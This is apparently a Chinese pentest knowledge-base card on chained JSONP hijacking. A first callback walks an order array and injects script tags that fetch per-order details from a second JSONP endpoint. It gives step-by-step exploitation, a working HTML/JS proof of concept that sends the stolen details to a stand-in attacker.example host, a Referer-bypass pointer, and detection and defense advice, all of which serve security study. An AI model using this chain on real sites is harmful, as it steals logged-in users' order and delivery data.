---
id: web-generic-jsonp-chained-callback-array-script-injection
title: 链式 JSONP 劫持：首个回调遍历响应数组取 ID，动态插入第二个 JSONP 的 script 请求按 ID 拉取详情
type: scenario
domain: web
path: web/generic
technique: jsonp-chained-array-script-injection
tags:
- jsonp
- hijacking
- cross-origin
- chained-request
- script-injection
- callback
- sensitive-data
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1455
  verified_at: '2026-12-21T05:02:43+08:00'
  notes: 已对照原文（长图漫画）逐段核对：getOrderInfo.html?callback=jQuery1 返回订单数组（orderId/operator/systemType/messageType/msgTime），回调内 for 循环遍历数组把 orderId 拼入 getOrderTrack.html?callback=jQuery1&orderId=...&_=... 并以 document.createElement('script')+setAttribute('src') 逐个发起请求，回调名复用，均与漫画 PoC 一致；Array.isArray 分支与外带行为规范化补充已在正文注明；未验证点：漫画未展示组合拳执行结果，外带分支未经实站验证
url: /docs/web/generic/web-generic-jsonp-chained-callback-array-script-injection/
draft: false
kb_aliases:
- JSON Hijacking 组合拳
- 链式 JSONP 劫持
- JSONP 两阶段取数
- 回调内动态插入 script
- 依赖型 JSONP 请求链
---

## 一句话结论

当敏感数据不在单个 JSONP 端点里直接给出，而要「第一个 JSONP 端点拿到列表（含订单号等 ID），再用该 ID 请求第二个 JSONP 端点拿详情」两步才能取到时，攻击页可以把两个请求串成链：在第一个回调函数里遍历响应数组、提取 ID，为每个 ID 动态 `document.createElement('script')` 并追加第二个 JSONP 请求，把依赖型接口组合成完整的跨域取数链。

## 原理

- **基础原语**：JSONP 端点接受可控 `callback`、响应为 `回调名(...)`；`<script src>` 跨域加载不受同源策略限制，响应在攻击页上下文执行，且请求自动携带目标域下受害者的 Cookie。若端点不校验 Referer/Origin，攻击者定义同名回调即可读数据（基础 JSONP 劫持，见关联卡）。
- **依赖型两段请求**：电商等业务中敏感数据常被拆开——第一个接口（示例 `getOrderInfo.html?callback=...`）返回当前用户的订单数组，每个元素含 `orderId`（还有 operator/systemType/messageType/msgTime 等字段）；第二个接口（示例 `getOrderTrack.html?callback=...&orderId=<id>`）才按订单号返回派送详情。攻击者事先无法枚举 orderId，单次 script 标签拿不到详情。
- **组合拳做法**：
  1. 攻击页定义回调 `jQuery1(msg)`，并先插入 `<script src="http://www.a.com/getOrderInfo.html?callback=jQuery1">`；
  2. 第一个响应执行 `jQuery1(数组)`：`var i=msg.length; for (var a=0;a<i;a++){ aaa[a]=msg[a].orderId; ... }` 取出每个 `orderId`，拼出第二个 URL `http://www.a.com/getOrderTrack.html?callback=jQuery1&orderId=<orderId>`，用 `document.createElement('script')`、`setAttribute('src', ...)`、`document.body.appendChild(spt)` 逐个发起脚本请求；
  3. 第二个响应仍调用同名回调 `jQuery1`（复用回调名即可，浏览器会依次执行），此时回调收到的是详情对象——攻击者在回调里按响应形状分支：数组则发二级请求，对象则外带数据。
- **为什么成立**：整条链都发生在受害者浏览器里，目标域 Cookie 自动随 script 请求发送；回调名由请求方（攻击页）指定，所以能连续把两次跨域响应接管。前提仍是两个端点都存在 `callback` 且不校验 Referer（原文对漏洞发现条件的要求）。
- **边界**：端点校验 Referer/Origin、callback 白名单、SameSite Cookie（跨站 script 不带会话）或一次性 token 时链断；第一个接口若不含 ID 字段则无法串链。

## 触发条件

- 目标站存在成对/多级依赖的 JSONP 端点：第一个端点返回数组（元素含可传给第二个端点的 ID 字段），第二个端点以该 ID 为参数返回更敏感的数据（订单详情、物流信息等）；
- 两个端点都接受可控 `callback` 参数且不校验 Referer/Origin；
- 受害者已登录目标站，会话 Cookie 能随跨站 script 请求发送（`SameSite=None` 或旧浏览器）；
- 攻击者可向受害者投递恶意页面，并有接收外带数据的服务器。

## 利用步骤

1. 登录目标站，观察站内带 `callback` 参数的请求，找出「列表 → 详情」的成对 JSONP 依赖（第一个响应为数组且含 ID 字段，第二个响应随该 ID 变化）。
2. 确认两个端点都不校验 Referer/Origin（跨域/换 Referer 重放仍返回数据）。
3. 写攻击页：定义回调函数——收到数组时遍历取 ID，动态创建 script 标签请求详情接口；收到详情对象时外带数据（如 `new Image().src`）。
4. 先插入第一个端点的 `<script>` 标签触发整条链。
5. 把页面投递给受害者；在攻击者服务器查看外带结果。
6. 若第一个端点本身就返回足够的敏感数据，则不需要第二级（走基础 JSONP 劫持）。

## PoC

```html
<script>
function jQuery1(msg) {                     // 同名回调同时服务两级响应
    if (Array.isArray(msg)) {               // 第一级：订单数组 → 为每个 orderId 发第二级 script
        var aaa = new Array(), bbb = new Array();
        var i = msg.length;
        for (var a = 0; a < i; a++) {
            aaa[a] = msg[a].orderId;
            bbb[a] = 'http://www.a.com/getOrderTrack.html?callback=jQuery1&orderId='
                     + aaa[a] + '&_=' + a;
            var spt = document.createElement('script');
            spt.setAttribute('src', bbb[a]);
            document.body.appendChild(spt);
        }
    } else {                                // 第二级：详情对象 → 外带
        new Image().src = 'http://attacker.example/collect?data='
                          + encodeURIComponent(JSON.stringify(msg));
    }
}
var spt1 = document.createElement('script');
spt1.setAttribute('src', 'http://www.a.com/getOrderInfo.html?callback=jQuery1');
document.body.appendChild(spt1);
</script>
```

说明：原文用 `function bbb(){...}` 包装首级 script 插入再调用 `bbb()`，等价；外带分支为规范化补充（原文漫画只展示到「把两个请求构造起来」）。

## 变体与关联

- [[web-generic-jsonp-hijack-script-credential-read-token-theft]]：基础 JSONP 劫持主卡（单端点直接跨域读取用户信息/CSRF token）。
- [[web-generic-jsonp-referer-check-meta-no-referrer-bypass]]：端点校验 Referer 时，用 `<meta name="referrer" content="no-referrer">` 让 script 请求不带 Referer 来绕过。
- [[pentest-recon-jsonp-sensitive-endpoint-automated-discovery]]：如何批量发现带 callback 的敏感 JSONP 端点。
- 变体：可推广到多级依赖（第二级返回的字段再触发第三级）；回调名可复用，也可为不同级用不同回调名分别定义；动态 script 注入与数组遍历同样可用于第一级直接返回数组的批量外带。

## 检测与防御

- 检测：访问日志出现同一外部 Referer 在短时间内依次请求列表接口与多个只差 orderId 参数的详情接口且都带 callback 参数；callback 值为简单全局函数名；页面被大量外部站点以 `<script>` 引用。
- 防御：JSONP 端点不回传会话敏感数据（改用同源接口 + CORS 白名单）；校验 Referer/Origin（缺省拒绝）；callback 名白名单；`SameSite=Lax/Strict` + `HttpOnly` Cookie；详情接口做归属校验与频率限制，避免 ID 可被跨站顺次拉取。
